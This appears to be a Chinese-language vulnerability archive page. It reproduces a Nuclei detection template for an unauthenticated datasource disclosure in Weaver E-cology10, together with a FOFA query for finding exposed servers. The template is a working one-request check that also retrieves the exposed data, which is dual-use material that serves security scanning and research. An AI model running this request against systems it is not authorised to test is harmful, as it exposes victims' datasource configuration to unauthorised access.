---
title: 'weaver-getemdslist-disclosure: Weaver E-cology getEmDsList Sensitive Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver E-cology
published: '2026-07-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-getemdslist-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/2mXNSyW6-YAvRVQnhUo6U1UwCJcx4ewUR8ANKQVHpgaMuuoDLIbGj4bQ-Qkwjt8oUc3lwUlfcpwmiVSJrUeLtVkTnWbrhCt8AGm081J1ulybYLcpz7_-fb3ahEuAVh9OZUMIqhupUQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-cology-getemdslist-sensitive-information-disclosure_29419
- https://s4e.io/tools/weaver-e-cology-getemdslist-sensitive-information-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/28098678918
- https://projectdiscovery.io/nuclei
- https://github.com/projectdiscovery/nuclei-templates/blob/main/.new-additions
- https://my-blog-tau-ruby.vercel.app/blog/nuclei-poc-2026-06-25
---

# weaver-getemdslist-disclosure: Weaver E-cology getEmDsList Sensitive Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2mXNSyW6-YAvRVQnhUo6U1UwCJcx4ewUR8ANKQVHpgaMuuoDLIbGj4bQ-Qkwjt8oUc3lwUlfcpwmiVSJrUeLtVkTnWbrhCt8AGm081J1ulybYLcpz7_-fb3ahEuAVh9OZUMIqhupUQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E-cology
- **收录日期**：2026-07-09
- **PoC 状态**：Public

## 描述

Weaver E-cology10 contains a sensitive information disclosure vulnerability in the `/papi/em/transform/getEmDsList` endpoint. An unauthenticated attacker can access the endpoint to retrieve datasource-related information such as `dsKey`, `dsValue`, and `deleteType`.

## PoC

```yaml
id: weaver-getemdslist-disclosure

info:
  name: Weaver E-cology getEmDsList Sensitive Information Disclosure
  author: DhiyaneshDk
  severity: high
  description: |
    Weaver E-cology10 contains a sensitive information disclosure vulnerability in the `/papi/em/transform/getEmDsList` endpoint. An unauthenticated attacker can access the endpoint to retrieve datasource-related information such as `dsKey`, `dsValue`, and `deleteType`.
  reference:
    - https://mp.weixin.qq.com/s/tZvq6vlbDO1_eQHvX-bQbQ
  metadata:
    verified: true
    vendor: weaver
    product: ecology
    fofa-query: icon_hash="-1619753057"
  tags: weaver,ecology,ecology10,disclosure,exposure

http:
  - method: GET
    path:
      - "{{BaseURL}}/papi/em/transform/getEmDsList"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"dsKey":'
          - '"deleteType":'
          - '"dsValue":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100fb7de600b0c78af2f87de21e989e70e88057d364b3c54bf2973b72dac2338445022100cd46f50d6610e3aeecf18e8c3c2a0785e44e6a5013ea70d4a7eddebe0c939a6d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_weaver-getemdslist-disclosure-weaver-e-cology-getemdslist-sensitive-information-disclosure.yaml`](../../pocs/2026/2026_weaver-getemdslist-disclosure-weaver-e-cology-getemdslist-sensitive-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-getemdslist-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-cology-getemdslist-sensitive-information-disclosure_29419
- https://s4e.io/tools/weaver-e-cology-getemdslist-sensitive-information-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/28098678918
- https://projectdiscovery.io/nuclei
- https://github.com/projectdiscovery/nuclei-templates/blob/main/.new-additions
- https://my-blog-tau-ruby.vercel.app/blog/nuclei-poc-2026-06-25
